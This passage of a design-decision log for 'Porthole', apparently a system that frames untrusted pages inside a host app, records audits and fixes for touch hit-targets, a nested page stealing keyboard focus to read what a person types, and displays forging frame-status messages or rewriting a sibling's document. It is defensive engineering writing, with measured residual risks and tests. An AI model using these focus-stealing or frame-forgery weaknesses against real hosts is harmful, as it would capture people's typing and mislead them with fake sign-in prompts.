44 CSS px centred on its bubble (its own size where the bubble is larger). The bubble looks the same.

- **Where.** In the shell's own layer, as an invisible `::before` on each marker (`.touch>.marker`,
  `max(100% + 2px, 44px)` square, centred). The browser's own hit test then gives the press to the
  layer, so it follows the path a press on the bubble takes today, unchanged: stopped in the shell's
  first window listener, read through the platform's getters, and reported `activated` only for a
  trusted click with the main button whose target is the layer, with the bubble's own box as
  `rect`. Nothing the page draws or sends can make a box like this, and the host's gate (transient
  activation, its own shown ids) is unchanged.
- **When.** While the last trusted `pointerdown` or `pointermove` was a finger or a pen
  (`pointerType`, read through `PointerEvent.prototype`'s getter kept before content runs). Before
  any pointer is seen, while `(any-pointer: coarse)` matches (a phone, a tablet, a laptop with a touch
  screen). A mouse moves before it presses, so its first move takes the boxes away, and a mouse
  press is hit-tested on the bubbles alone, as before, even on a touch laptop. That is why
  `(pointer: coarse)` alone was not used: it describes the main pointer, so a touch laptop would
  never get the boxes. `(any-pointer: coarse)` alone was not used either: on that laptop a mouse
  would get them too. On Chromium, WebKit and Firefox under Playwright's `hasTouch`, both queries
  match (measured), so even the first tap gets the boxes.
- **Which marker.** A point on a bubble is that bubble's (the topmost, as before). Otherwise, among
  the markers whose 44 px box holds the point, it is the one whose bubble's centre is nearest
  (`MARKER_HIT`, spliced into the runtime and unit-tested on its own). The CSS only decides whether
  the layer gets the press; the shell's own geometry decides which marker it is.

**Trade-off.** On touch, a tap within 13 px above or below a bubble (5 px beside a "1" bubble,
13 px beside an empty one) is the marker's, not the page's. A marker in a line's gutter lies beside
the line's end, so its box can cover a few px of the words on the lines above and below. A tap
there opens the marker rather than reaching the paragraph. That is the point of a touch target.
The page still gets every tap past the box (tested). A touch laptop's first finger after a mouse is
hit-tested as the mouse left it (the boxes come with that finger's `pointerdown`, after the browser
has already picked its target), so that one tap gets today's small target. A mouse resting
unmoved over a box after a finger can click it: the boxes go with the mouse's next move.

**Rejected.** Taking the page's own events for a press near a marker (claiming a `pointerdown` on
the paragraph, then its `click`). WebKit makes no click of a tap on an element without a click
listener (P105), so the shell would have to report on `touchend` instead, a different path from a
click's, and the page would already have heard the press begin. Enlarging the bubble itself: it
would cover more of the words for everyone, mouse users included.

**No negative control.** This opens nothing and closes nothing: the press is still the trusted
click on the shell's own layer that P105's controls (`marker-click`, `marker-prevent`,
`marker-originals`) already hold. A weakening "no 44 px box" would be a missing feature, not a
broken defense, and the probes below fail without the boxes (checked by turning them off).

**Investigated with it (Raft QA, porthole#42).** (1) After the page scrolls itself
(`window.scrollBy`) and settles, under Chromium's iPhone 13 and Pixel 5: a tap or a mouse click at
the bubble's centre does report `activated`. A hover redraw replaces no marker's node (P105 keeps
them across draws), and the marker's node is under its bubble. `document.elementFromPoint` in the
frame answers the layer, not the marker, by design: the layer's shadow root is closed. (2) An
element's marker pinned at the frame's top once the element's start has scrolled above it takes a
mouse click and a tap at its drawn pixels, on all three engines and on main before this change.
Neither reproduced in Porthole's reference host. What QA saw is to be looked for in the viewer: a
host element over the frame's top edge, a tap's point not in the page's own coordinates, a
nested page's offset, or the host's guard on its view.

Tested: `test/annotate.test.ts` (the hit rule: on a bubble, 44 by 44 on touch only, the edges, a
bubble wider than 44, the nearest of two, a bubble over a nearer centre); `leak/annotate.spec.ts`
on Chromium, WebKit and Firefox (a touch screen, and Pixel 5 or iPhone 13): "on touch, a marker
takes a tap a few px off its bubble (44 by 44), after the page scrolled itself…" (11 px below and
above, 4 px beside, after a `scrollBy`, nothing heard by the content, 30 px off the page's own
tap); "…two markers' 44 px boxes overlap, a tap is the nearest bubble's"; "a paragraph's marker
pinned at the frame's top… takes a mouse click and a tap where it is drawn" (at its drawn
pixels); "a mouse is as before…" (a click 11 px below or 4 px beside the bubble is the page's,
with no touch and on a touch screen after a finger).

## P120 · 2026-10-29 · A nested page's keyboard: a fight is judged without the shell, the shell is asked to look, a key is no press where the pointer is seen · Superseded by P149

Amends P111. **Context.** The audit of P111's guard (2026-10-28, NG-1, P0 on Firefox; porthole#56):
a nested page that focuses its field as it loads and focuses it again whenever it loses focus read
the person's whole comment as they typed it in the host's composer, and was never stopped. Measured
again on aedc412 with the probes below (Firefox, the audit's page; the person clicks the composer
and types a 42-character sentence 70 ms a key): every key to the page, one `focusTaken`, not
stopped, focus left in the frame, 5 runs of 5. The page started while the person was already
typing: the rest of the sentence lost in 3 of 5 runs on Firefox, 2 of 5 on the headless shell and 1
of 5 on full Chromium, where the page's `comments.open`, called on the first key it got, reached the
handler.

What ended the guard's fight each time (traces of `src/platform/focus-guard.ts`): after a take-back
the page took focus again, the guard waited for the shell's word (P111), and the person's next key,
typed into the page, turned the page's and so the shell's activation on. The shell said its
activation turned on with no press or key on the host's page since, and the guard took the frame
for the person's. On the headless shell the first move itself ended so: the shell's first word, 11
ms after the move, said both that focus came in and that its activation was on (the key landed
before the shell's next frame). The audit's trace, a wait that gave up when focus left the frame
for a moment and so let the frame be, ends the same way. Measured too: the shell gets no event as
focus comes into or leaves its child frame (Chromium, Firefox), so it can only look; the host's page
sees the pointer over a frame on Firefox and the headless shell (`pointerover` on its element,
`:hover`), and on full Chromium nothing past the frame's edge, and the shell sees nothing of the
pointer over its child there either. A key and a press look the same in `userActivation`.

**Decision.**
1. **A fight is judged as 0.13 judges it.** A take-back in progress is a fight when it undoes the
   page's own move: a take-back, `focusField`, a wait from a text field that moved on, or the person
   leaving a frame that took focus itself for a text field. In a fight, a nested page's frame that
   takes focus again is the person's only by a Tab, the host's own move, or a press the engine shows
   (P109's rules); its shell isn't asked. Otherwise it is taken back at once and counted as a
   take-back that failed (three within 10 s stop the display, whether or not the host's page saw
   typing). An activation the shell says turned on during a fight against its frame is uncertain
   (P111's word for a stall's): no one's gesture until it lapses, for `comments.open` too. The person
   leaving a nested page they moved into for the host's composer is no fight: going back in within
   300 ms waits for the shell's word, as at first.
2. **A wait from a text field doesn't end with the frame let be.** If focus left the frame for
   nothing or for the field, with no press on the host's page since, it is the page's move still:
   watched as a take-back is, focus on nothing given back and counted.
3. **The host asks the shell to look.** As the guard starts waiting on a move into a nested page's
   frame it sends the shell `porthole/shell/look` (`{ n }`); the shell looks at once and answers
   with its state naming the ask (`asked: n`). An answer that says focus is in the frame decides the
   wait: its activation if a press could have made it, else the page's move, taken back. The shell
   passes no message of the host's in its own namespace to the page.
4. **A key is no press where the host's page sees the pointer.** Where it shows the pointer over its
   frames (Firefox; Chromium and WebKit where the frame is in their process, learned from a
   `pointerover` on one of the page's frames; full Chromium never), the shell's activation counts as
   a press only if the pointer is over the frame and came over it since the person last typed on
   the host's page, or that typing was more than a second before (`pressPossible`). Otherwise the
   move is the page's, taken back without waiting, and `comments.open`'s gesture isn't there.

**Measured** (Firefox 155, Chromium 153 full and headless shell, Playwright 1.63, on a box at load
15 to 20; the probes below, 6 runs each): the page from its load, Firefox: at most 2 keys of the
sentence to the page and 2 lost, three take-backs, stopped every time; Chromium and full Chromium,
no key lost (a page can't take focus back on its own blur there). The page started while the
person types: at most 1 key to the page on every engine, Firefox stopped every time, no
`comments.open` reaching the handler. Under load (two cores, four workers, 5 runs each), P109's
keyboard cases and these: 35 of 35. The ask, measured on its own: full Chromium 24 of 24 with it
(with or without the pointer over the page before), 3 of 4 without; the headless shell 12 of 12
where the pointer had been over the page, 7 of 12 where it never was.

**Threat it re-opens.** None: no gate or default loosens; the keyboard rule and `comments.open` are
stricter.

**Cost.** In a fight, a person who presses back into a nested page within 300 ms of focus landing in
the host's field has it taken back on full Chromium (elsewhere a press the engine shows counts); a
Tab, or a press once the fight is over, gets in. Where the pointer is seen, an assistive
technology's activation in the page within a second of typing on the host's page, with the pointer
elsewhere, is taken back; a Tab, or one a second later, keeps it. One message each way per wait.

**Residual.** On full Chromium neither the host's page nor the shell sees the pointer over the
page: a key the person types into it before the shell answers the ask (the time a message takes
between the processes) is taken for a press, and the page keeps the keyboard and gets
`comments.open` (0 of 24 measured). Where Chromium keeps the page's frames in the host's process
(the headless shell; a person's Chrome without full site isolation, Chrome on Android), the page's
input runs before the ask: there the same holds until the host's page has seen the pointer over one
of the page's frames (5 of 12 in the probe's timing, its first key 10 ms after the page's move; the
review of P120: a `comments.open` 990 ms after the leaked key reached the handler 2 of 2). 0.13
took such a move back (no press shown), so there nested is weaker than 0.13's guard; it has been
since P111, and P120 narrows it. The guard is best effort on every engine (Raft, porthole#56): a
page gets the keys typed before focus is back.

**Tested.** `test/nested.test.ts`: `pressPossible` and the rule with it; the shell, run against a
stand-in of its window, answers an ask at once naming it and passes none of the host's words in its
namespace to the page. `leak/served/nested.spec.ts` on full Chromium, the headless shell and
Firefox: "a page that holds the keyboard from its load and takes it back on its own blur gets none
of what the person types in the host's composer, and is stopped (P120)" (fails on aedc412 on
Firefox, 5 of 5). `leak/served/nested-keyboard.spec.ts`: "a page that starts taking the keyboard
back on its own blur while the person types in the host's composer gets none of the rest, opens no
composer, and is stopped (P120)": a race (whether a key lands before the shell looks), so it is no
control's probe and runs in a file of its own, as P111's stall race does. The nested suites and
P109's keyboard cases (`leak/served/runtime.spec.ts`) pass on all three. Negative control
`nested-fight` (a nested frame that takes focus back in a fight is let be) fails that probe on
Firefox and nothing on Chromium. `shell-host-input` alone now fails nothing where the pointer is
seen (the pointer rule holds its probe too); with `pointer-rule` (the rule out) it fails it on
Chromium and Firefox, as it did alone before. (After its review, the pointer rule judges the
activation as it turns on, a real press there: `shell-host-input` alone fails its probe again, as
in P111, and `pointer-rule` is a control of its own, below.) WebKit wasn't run (its libraries are missing on this
box); it refuses a cross-origin frame's `focus()` without a gesture of its own (P111, measured).

**Rejected.** Waiting for the shell in a fight (what failed). Taking every unjudged move back at
once and giving focus to the frame if the shell then says it was a press: the page would hear a
blur and a focus on every real click (a menu that closes on blur closes). The shell telling a press
from a key: it gets no event as focus comes into its child, and `userActivation` doesn't say
(measured). The host's pointer as a cue on full Chromium: it stops at the frame's edge, so a
real click would be taken back.

**After its review** (2026-10-29, OK to merge: NG-1 fixed on Firefox, the headless shell and full
Chromium, under load too; non-nested frames as in 0.13; the controls fail as they should).
- **P120-2 (P3).** `pressPossible` was read when a move or a `comments.open` was judged, not when
  the activation turned on: one it refused (within a second of typing, the pointer elsewhere) was a
  gesture once that second was over, while its own second still ran (about a keystroke's time;
  shown by driving the guard directly). Now judged as it turns on, from the person's typing and the
  pointer then, and carried on the shell's word (`keyed`) while it stays on. Tested:
  `leak/served/nested.spec.ts` "an activation that came as the person typed, the pointer elsewhere,
  is no gesture a second on either (P120, after its review)" (the guard driven in the browser, every
  engine; it failed before), negative control `pointer-rule` (the rule out) on Chromium and
  Firefox.
- **P120-1 (P2, since P111).** Chromium with the page's frames in the host's process: named in the
  Residual above and in THREAT_MODEL §7, the engines and when. Not redesigned here: the host can't
  tell such frames before the pointer has been over one from out-of-process ones, which never show
  it.
- **P120-3 (P3, observed once, not reproduced in about 45 runs).** On Firefox under load, a page
  calling `focus()` every 520 ms kept the keyboard: a word went nowhere (focus on `<body>`), then
  the page took it from there, a move from `<body>` that the guard lets be. The same path is in
  0.13's code. Suggested, not done: judge a move from `<body>` into a frame just after a text field
  lost focus, with no press since, as a move from that field.
- **P120-4 (P3, docs).** THREAT_MODEL §7 said a page's `comments.open` on a key it got reaches no
  handler; that holds on Firefox and full Chromium, not on Chromium with frames in process. Now
  said so.

**Revisit when** an engine shows the host's page or a frame's parent the pointer over an
out-of-process frame, says what turned activation on, or tells a frame's parent as focus comes
into it; or a host can tell a frame in its own process from one out of it before the pointer has
been over one (then a first move into a nested page there is judged as 0.13 judged it, P120-1).

## P121 · 2026-10-29 · After the audit of 0.14.2: a nested page's shell held to its own label outside `/server`, one source for its files' CSP, what `clearSelection` tells the page, `tracked` guarded · Superseded in part by P149 (a nested page's shell held to its own label, one source for its files' CSP)

Amends P114 and P115. From the audit of aedc412 (2026-10-29; no P0 or P1): two findings on nested
pages (M1, P2; M2, P3) and two on annotations (AN-1, P2; AN-2, P3).

- **M1.** P114's rule, that a nested page's shell runs on a `porthole-` label of its own where
  nothing else is served, was held by `/server` alone. A content Worker of a host's own (ADOPTING
  "Nested pages") had it as a duty, with no check behind it: `nestedShellResponse` took any origin,
  the shell ran wherever it was served, and `createHost` framed a nested page located on any
  content origin. A Worker that kept 0.14.0's layout (the shell on its scope's label) rebuilt
  porthole#56 without an error.
- **M2.** A Worker of a host's own had to write a nested page's CSP sandbox (`sandbox
  allow-scripts`) and its scripts' (`sandbox`) by hand; `/server` built them inside its own code.
- **AN-1.** THREAT_MODEL §7 and P115 said the clear gives the page nothing new. It gives the page no
  power, but the page sees it: the message, and a `selectionchange` to nothing with no press of its
  own (the audit's probe, Chromium and Firefox). ADOPTING cleared when "the selection was used (a
  comment posted, a draft added)", so in a comment mode where a draft is added before anything is
  posted, the clear told the page that a draft exists on its words, and when: what ADOPTING's
  `mayPassOn` rule keeps from a page that can pass it on.
- **AN-2.** `tracked` (P112) moves a host's card at the page's will, up to 60 times a second, but
  §6's guard (no press for 500 ms after a view appears or moves) didn't name it, and ADOPTING's
  React example (P118) moved the card without arming it again.

**Decision.**
1. **The shell on its own label, held where Porthole can hold it.** `isNestedLabel` and
   `PORTHOLE_LABEL_PREFIX` move to `isolation/served.ts` (re-exported from `/server` as before),
   with `onNestedLabel(origin)`. `createHost` refuses a nested config's location whose host's first
   label isn't a shell's (`checkFrameLocation(..., nested)`): no frame is made, a host error
   (`locate`) says why, the outcome is blocked (`locate`). The shell returns at once, framing
   nothing and saying nothing, on any origin whose first label isn't one. `nestedShellResponse`
   throws for such an origin, or a page on another origin, and `frameShellScript` for a page on
   one. What else a Worker of a host's own answers on that label stays its duty (THREAT_MODEL S3):
   Porthole can't see its routes.
2. **`nestedFileCsp(role, directives)`** (`/server`): a page's directives and `sandbox
   allow-scripts`, a script's and `sandbox`, any other file `default-src 'none'; sandbox`; then
   `frame-ancestors` (`nestedAncestors`). `/server` uses it for every nested page and file, and
   ADOPTING's table for a Worker names it.
3. **`clearSelection` is said to tell the page when.** THREAT_MODEL §7 and P115 say so. ADOPTING
   clears on every close of the composer (posted, a draft added, dismissed), or as it opens, or
   leaves it to the person's next click; never only when a draft is added, above all for a page
   `mayPassOn` says to keep drafts from.
4. **`tracked` is guarded.** §6 names it; ADOPTING arms a card that follows a mark again each time
   it moves more than a few px (re-arming on every report would let a page that keeps its mark
   moving keep the card inert, which only costs its own comments).

**Threat it re-opens.** None. A Worker of a host's own that served the shell on another label
than `nestedLabelOf`'s now fails closed (the display is blocked) where it ran before.

**Tested.** `test/nested.test.ts`: `frameShellScript` and `nestedShellResponse` refuse the scope's
origin and a page on another origin; `onNestedLabel` takes `nestedLabelOf`'s form only (not a
shorter one, not one below another label); `checkFrameLocation` refuses a nested page's location on
the scope's label, as before for a config that doesn't nest; the shell's script, moved to the
scope's origin and run against a stand-in of its window, frames nothing and says nothing;
`nestedFileCsp` per role, never `allow-same-origin`. `/server`'s nested answers are unchanged
(its tests pass as they were). `leak/served/nested-siblings.spec.ts` on full Chromium, the headless
shell and Firefox: "[nested-label] a nested page located on its scope's label, not a shell's own, is
refused before a frame is made (P121)". Negative controls: `nested-host-label` (the host's check
out) fails it on Chromium and Firefox; `nested-shell-origin` (the shell's out) fails nothing alone,
the host's check holding first; `shell-label`, which serves the shell on its scope's label, now
runs with both (`shell-label,nested-host-label,nested-shell-origin`) and fails `[nested-siblings]`
and `[nested-label]` as `shell-label` alone did before. WebKit wasn't run (its libraries are
missing on this box). AN-1 and AN-2 are documents only: the audit's probe of the clear is its own.

**Rejected.** A conformance case in `defineHostConformance` asking a host's content domain for a
non-nested address on a shell label (the audit's suggestion): it needs a known scope label and a
second display kind from the app under test, and what it would hold (a Worker's own routes) is the
host's; left for when a host with its own Worker asks for one. Hiding the clear from the page:
the `selectionchange` gives it away whatever the message says.

## P122 · 2026-10-29 · After 0.14.4's CI: no press within 250 ms of the person's key, and the pointer rule reads the typing before an activation · Superseded by P149

Amends P120. **Context.** CI on 0.14.4 (run 40822963445, `loopback (chromium-oopif)`): P120's
case "a page that starts taking the keyboard back on its own blur while the person types…" failed
on full Chromium with nothing taken back: the page read the whole secret, 35 keys. P120 measured 0
of 24 on this box. On full Chromium neither the host's page nor the shell sees the pointer over the
page, so the first move from a text field waits for the shell's word, and the host asks the shell to
look at once (P120); on CI's runner the person's next key reached the page, and its activation the
shell, before the ask did, and the guard took the activation for a press. That is the race P120
named as residual, and the probe's timing (its first key a few ms after the page's move) sits in
it. P120's bar was a frame in 0.13, which took such a move back.

CI on P120's pull request (run 40820197982) also showed the control `shell-host-input` blind on
the headless shell and WebKit. P120 (after its review) judged whether the shell's activation could
be a press as it turned on, from the person's typing then, but read that typing when the shell's
report arrived: on a fast runner the person's first key in the composer, after their real press in
the page, came before the report, and the press was taken for a key. And `navigate-guard` failed
there because one of its probes errored ("Frame was detached") where the display it stood on
restarted under the control, instead of failing by its verdict.

**Decision.**
1. **No press within `KEY_PRESS_MS` (250 ms) of the person's key** on the host's page: a move into
   a nested page's frame that soon after the person's last key is the page's (taken back at once,
   no wait for the shell), and a shell's activation that turned on that soon after a key typed
   before it is uncertain (no one's gesture until it lapses, `comments.open` included), on every
   engine. A hand on the keys doesn't reach the pointer and press that fast: the Keystroke-Level
   Model gives 400 ms to the hand's move from the keys to the mouse alone (Card, Moran and Newell,
   1980). A page that takes the keyboard while the person types does it within one of their keys,
   so the race with the shell's answer no longer decides it.
2. **The pointer rule reads the typing before the activation.** The guard keeps the last two
   seconds of the person's typing; whether an activation could be a press (P120's `keyed`), and
   whether it came within 250 ms of a key, are judged from the last key before it, never one
   typed after. The shell sees its activation at a look, up to a look's gap (`gap`, at most
   `SHELL_STALL_MS`) after it turned on: only a key before the look before counts (CI's runner
   typed in the host's composer within that gap after its press in the page).
   *What this loosens* (added after the maintainer's review, porthole#81): P120's follow-up judged
   an activation by the latest key the host's page had seen; this judges it by the last key before
   it. A key the host's page sees after an activation turned on no longer counts toward calling
   that activation a keystroke, so fewer activations are marked as one. It has no control of its
   own; P123 accepts the keyboard as a risk instead of bounding it further.
3. **In-set link probes fail by their verdict**: their clicks in the frame are part of the verdict
   (`clickIn`), so a display that restarts under `navigate-guard` fails them as the wall seen to
   fail, not as an error.

**Cost.** A real press into a nested page within 250 ms of typing on the host's page is taken back
(the person's next press gets in). The honest cases that type in the host's composer and then press
the page now pause 400 ms between, as a hand does: Playwright pressed 45 ms after the last key.

**Residual.** On full Chromium, a person typing slower than one key in 250 ms: a key that lands
in the page within the time a message takes between the processes after the page's move still
passes for a press; on Chromium with frames in the host's process, until the pointer has been over
one of the page's frames, within the time the page's input runs before the ask.

**Tested.** `test/nested.test.ts`: a move within `KEY_PRESS_MS` of the last key is the page's, a
press the engine shows still counts. `leak/served/nested-key.spec.ts` (the guard driven directly,
on a page that never saw the pointer, every engine): an activation 30 ms after the person's key is
no gesture; a key typed after the press, before the shell's look saw it, changes nothing (that
part failed on the first cut of this decision, as CI's `shell-host-input` showed). Negative control
`key-press` (the window out) fails it on Chromium and Firefox; its own file, because the cases that
race the shell's answer stand on the rule by chance and are no control's probes. P120's guard test
puts its activation 300 ms after the key, so it stays `pointer-rule`'s alone. `shell-host-input`
fails its probe again with the typing before the activation read (locally on Chromium and Firefox;
CI's runners are the measure). The nested suites, P109's keyboard cases and the in-set link cases
pass on full Chromium, the headless shell and Firefox; `navigate-guard`, `pointer-rule`,
`nested-fight` fail exactly their probes on Chromium and Firefox. WebKit only in CI.

**Revisit when** an engine tells a frame's parent what turned activation on, or as focus comes into
it (then the press itself can be told from a key, and the window can go).


## P123 · 2026-10-29 · A page taking the keyboard is an accepted risk; the guard stays best effort · Superseded in part by P149 (the risk stays accepted; the guard is gone)

**Context.** P109, P120 and P122 built a guard that gives the keyboard back when a display moves
focus into its frame while the person types in the host's page. P122's review (porthole#81) showed
what it can't do on a nested page: a person typing slower than one key per 250 ms (most people,
phones included) isn't covered, and the page chooses when to take focus, so it can wait out any
window. The owner (xxchan) and the maintainer agreed on 2026-10-29 that this class isn't worth more
work.

**Decision.** A display taking the keyboard (`focus()` and the like) is an accepted risk, listed in
THREAT_MODEL §5 "Out of scope". The existing guard stays, as best effort: it takes the keyboard back
and stops a display that keeps taking it, where it can tell. No new rule is added to cover more
typists or timings.

**Why.**
- **Browsers don't let a host prevent it.** Any frame the person can type into can take focus. Other
  hosts of untrusted pages live with the same property; on Chrome, a claude.ai Artifact that calls
  `focus()` in a loop takes the keyboard from the message box (Raft's test, porthole#56).
- **The person sees it.** Their text stops appearing where they type.
- **The walls that matter hold without it.** A page can't reach the host's origin, its storage or
  another display, and a nested page's sealed address stays in a shell no content shares (P114,
  P121). Those stay airtight requirements.
- **More rules cost real use.** A wider window takes back real clicks: P122's 250 ms rule already
  takes back a press within 250 ms of a key and leaves `comments.open` refused until the person
  pauses. Enter and Escape count as keys there too.

**Known and not fixed** (porthole#81): typists slower than 250 ms per key on a nested page; the
probe types at 70 ms per key, so CI doesn't measure them; the usability costs above; P122's
looser reading of the typing before an activation.

**Revisit when** a browser gives a frame's parent a way to keep focus or to know what turned
activation on, or a host reports a real loss the person didn't notice.


## P124 · 2026-10-29 · A frame status is the word of Porthole's pages: never an opaque frame's, and in a frame that speaks, only its run's first document's · Accepted

Amends P040 and P050. **Context.** The audit raft-security-audit#16 (Cato, medium) found that any
frame could send `porthole/notifications/frame-status`: an opaque widget, a served page, an MCP
Apps view, or a nested page through its shell. The host took it as P040's word of Porthole's
server: the display's `outcome` became `blocked` with the content's reason and code
(`host/outcome.ts`), and a host drew its own fallback in Porthole's wording (`frameFallback`, the
default of `PortholeView`: "Open this in a new tab to sign in", "You can't open this anymore") with a
link out of the page. Content could speak as the host and as Porthole, push the person to a sign-in
somewhere else, and hand the host's `onOutcome` any code it liked.

**Why the message can't say who sent it.** The pages that say it (`statusPage`, `enterPage`,
`appStatusPage`, `statusPageOf`, a host's gateway's) are documents of the frame's own window and,
but for a redirect entry's (P068, the host's own origin), of the content's own origin: the
transport's checks (the frame's window, its origin) let content's message through as they let
theirs. A secret for them to echo would have to reach a status page and no content of the same
origin and window (a fragment, a cookie, the window's name: content reads each), and a channel the
shell hands the host (a `MessagePort`) is no wall where the shell shares the content's realm
(ARCHITECTURE, boundary 4), nor is the shell who says it. What content can't change is where a
frame's documents come from and which word each says first.

**Decision.** The host takes a frame status only where content can't have said it (`watchOutcome`):
1. **An opaque frame: never.** Its only document is the host's shell, the content inside it: no page
   of Porthole's server loads in a `srcdoc` frame.
2. **A frame that speaks** (a served shell, an MCP Apps view through the sandbox proxy, a nested
   page's shell): **only before anything else was heard from it in the run.** Every document
   Porthole serves with content in it says Porthole's word first, before any of the content's code
   runs: the shell's `ui/initialize` (a served shell carries its page as data and runs it once its
   own document has loaded), the sandbox proxy's `sandbox-proxy-ready` (before its host sends the
   view), and through a nested page's shell the page's own runtime's hello (the shell's
   `porthole/shell/` words go to the focus guard, never to the display). A status page says
   nothing but its status. Messages from one document to one window arrive in order, so a frame
   status before any other word is the run's first document's, a page of Porthole's (or a
   gateway's, or the host's own, P068): taken, as before. One after any other word is dropped.
3. **A url-mode app: as before.** It has no shell to speak first, shares its origin with the entry
   page and the status pages, and its scripts run before the host sees its load: its frame status
   is its own word (THREAT_MODEL S6: preview only code you trust).

A frame status the host doesn't take is dropped: no outcome, nothing for a fallback, no code to
`onOutcome`. The host hears a `hostError` of a new kind, `frame-status`, once a run (a flood is one
event), never a content error: it is a display trying to speak as Porthole, the host's to log or act
on, and nothing the agent can fix.

**What it changes.** A frame that speaks no longer tells a later block itself (P050's "even after
`loaded`" now holds for url mode only):
- A display without files starts again on any later load (P031), and its new run's first document
  tells the outcome; P050's framed page case already counted on that ("each mounting tells its own
  outcome"). The old run may hear the status page's word before its load: dropped, and one
  `frame-status` host error, a false alarm in that race.
- A display with files (P084) whose next page of the set is answered by a status page (access
  revoked mid-session) shows that page in its frame, the server's own words there, and the host
  isn't told `blocked`: it hears the host error, and the next mount tells.

**Threat it re-opens.** None: it narrows what a frame can make the host show. What stays open:
- url mode (above), where the app can still make the host show any fallback, with any code.
- A frame that speaks whose shell never runs: the content can't run either (it is the shell's to
  run), so nothing speaks and the outcome is `framing` or a timeout, as before.

**The invariant this rests on.** Every document a frame that speaks can hold is one Porthole
wrote first: a served page, a set's HTML page and a nested page reach the frame only carried inside
`shellDocument` (as `scriptJson`, rendered after the shell's synchronous `initialize()`), and an MCP
view only after the proxy's `sandbox-proxy-ready`. A frame status arriving after the shell's hello in
a run is therefore never a status page's. Whoever changes how `shellDocument` carries a page, or adds
a path that serves stored HTML as a frame's document by itself, breaks this rule and must revisit it
(raft-security-audit#16 review of this decision, Cato).

**Tested.** `test/outcome.test.ts` ("who may say how loading went (P124)"): an opaque frame's word
dropped before and after its handshake, told once; a served frame's first document that is a status
page still decides `blocked`, with its code; a served shell's content after its hello, before and
after the handshake, dropped; a nested page's word after its relayed hello, dropped; any other word,
malformed too, counts as the frame speaking; a url-mode app's word still taken; and through
`createHost`, an inline widget's `sign-in` is no outcome and one `frame-status` host error, no
content error. Before the change the first five failed. `leak/served/outcome.spec.ts`, four cases
(a served shell's content; a served artifact page as it loads; an opaque widget; a nested page,
through its shell and past it to the host's window), each saying `blocked` (`sign-in`, `denied`,
a code) and `entering`, at once and again: the outcome stays `loaded`, and the host hears one
`frame-status` error. Negative control `frame-status` (the rule out: every frame status taken)
fails exactly those four. The outcome, authorize and files suites and the rest of the leak suite
pass. Measured here on Chromium only (WebKit's and Firefox's libraries are missing on this box):
CI runs all three engines.

**Rejected.** A per-run secret for status pages to echo, or a `MessagePort` from the shell (above).
Having a nested page's shell also drop its page's frame status, as it drops its namespace: the
host's rule drops it already (the page's hello comes first), and a second wall no probe can see is
one PRINCIPLE 5 can't prove. Starting a display again on a dropped status, so the new run hears the
server: content could make a display start again at will (bounded by P031's count, as navigating
away is), for a block the frame already shows.

**After the audit of 0.14.5** (2026-10-30, Ferryman; Chromium's headless shell and Firefox, WebKit
not run). Rule 2 holds against a display's own content: no route was found to a first word in its
own run (navigating, reloading, redirecting, history, its own frames, a nested child posting to
`top`). It doesn't hold against another display of its scope.
- **P124-1 (P1). A served display of the same scope can speak first in another's run.** A scope's
  displays share one origin (P114: "the scope's other displays run content there with
  `allow-same-origin`"). A running display reaches every frame on the host's page (`top[i]`), and
  a new display's first document is same-origin to it as soon as it commits, before its shell's
  hello. It can add a script there that posts a frame status: the host takes it as the run's first
  word, with the sibling's reason and code, and hears no `frame-status` host error. Or it can stop
  or rewrite that document, so the shell never runs and the host infers `blocked: framing` from
  silence (P040). It needn't wait for a mount: a `location.reload()` it puts into a running display
  passes the shell's navigation guard and starts a new run (P031), up to three times. Every run, on
  both engines.
  - **Exposed:** any host that shows two served, non-nested displays of one scope on a page (an
    artifact's versions in one chat, a card beside its full view, a session's widgets and files).
    A view through the sandbox proxy is on its scope's origin too (not probed).
  - **Not exposed:** a nested page (its shell is on the `porthole-` label, P114), and a page with
    one display of its scope.
  - **Until it is closed**, THREAT_MODEL §4, §6, §7 and ADOPTING say the limit, and that such a
    host nests those displays, or takes a `blocked` outcome of one whose scope has another display
    running as unconfirmed. P125 will close it: either nested pages gain `served.storage`,
    `assets` and `egress.libraries` (so every served display can be nested), or a non-nested
    display's first document is served on a label no content runs on, before its content runs.
- **P124-2 (P2, since P081). A file set whose entry is no page never speaks.** `checkFileSet` asks
  only that the entry is one of the set's files. An entry such as `note.txt` or `pic.svg` is served
  inert, no shell loads, and the host infers `blocked: framing` (P040): the agent chooses one of
  Porthole's fallbacks. Planned: the entry must be a page (`checkFileSet`, `admitFiles` and
  `lintFiles` refuse another), and a ticket's answer for one is Porthole's status page.
- **P124-3 (P3, tests). No leak probe sees rule 1 alone.** The opaque forger speaks after its
  shell's hello, so rule 2 drops it already; the control `frame-status` takes out both rules at
  once, which hides that. Rule 1 is proven by `test/outcome.test.ts` only (DESIGN's row now says
  so). Planned: split the control in two, one per rule.

**Revisit when** a host needs a later block told in a display with files (then: start it again on a
dropped status, its next run's first document says it), or url mode gets a shell of Porthole's on
the app's origin.

## P125 · 2026-10-30 · A served display's word comes from a door no content of its scope can reach · Accepted

**Amends P040, P050, P124.** After the audit of 0.14.5 (2026-10-30): P124's "a frame status is
the word of Porthole's pages" held against a display's own content, but not against another display
of its scope. A scope's displays share one origin (P114), and a served display that isn't nested is
framed there, where the scope's others run content with `allow-same-origin`. One of them reaches a
new document of another's before its first script runs, and can speak a frame status (taken, no
host error), or stop or rewrite it so its silence reads as `framing` (P124-1); a reload it puts into
a running display starts a new run it can speak first in. So Porthole's word for such a display
can't come from its own frame at all.

**The rule.** A non-nested served frame's frame status is never taken by the host; blocked or
allowed is said either by the door frame or by the host asking `issue` before it builds the frame.

**Decision.** For a served display that isn't nested (a served shell, a page, a view through the
sandbox proxy), the host first makes a hidden **door**: a page of Porthole's server on the same
origin, in a frame of the host's own that no content can reach — `sandbox="allow-scripts"` (an
opaque origin, a fresh one each run), `allow=""`, `referrerpolicy="no-referrer"`, `aria-hidden`,
`tabindex=-1`, `inert`, 0×0, `visibility:hidden`, and **no `name`** (nothing targets it). The door
is at `<origin>/__porthole/door/<instance key>?ticket=<door ticket>`. Its one frame status decides:
a new state **`open`** (not `entering`, so it never meets url mode's `loads >= 2` rule) → the host
removes the door and makes the content frame as before; **`blocked`** (reason, status, code) → that
is the outcome, and no content frame is made; the door `load` then `SETTLE_MS` of silence →
`blocked: framing` (now trustworthy: only the door was ever in that frame).

The content frame of such a display is then **strict**: no frame status from it is ever taken (each
run, the first is dropped with one `frame-status` host error), and `framing` is never inferred from
its silence — a load with no hello is a `timeout`, decided early (load + `SETTLE_MS`). Every
reload or navigation (`navigatedAway` → `run()`) starts again with a new door, counted against
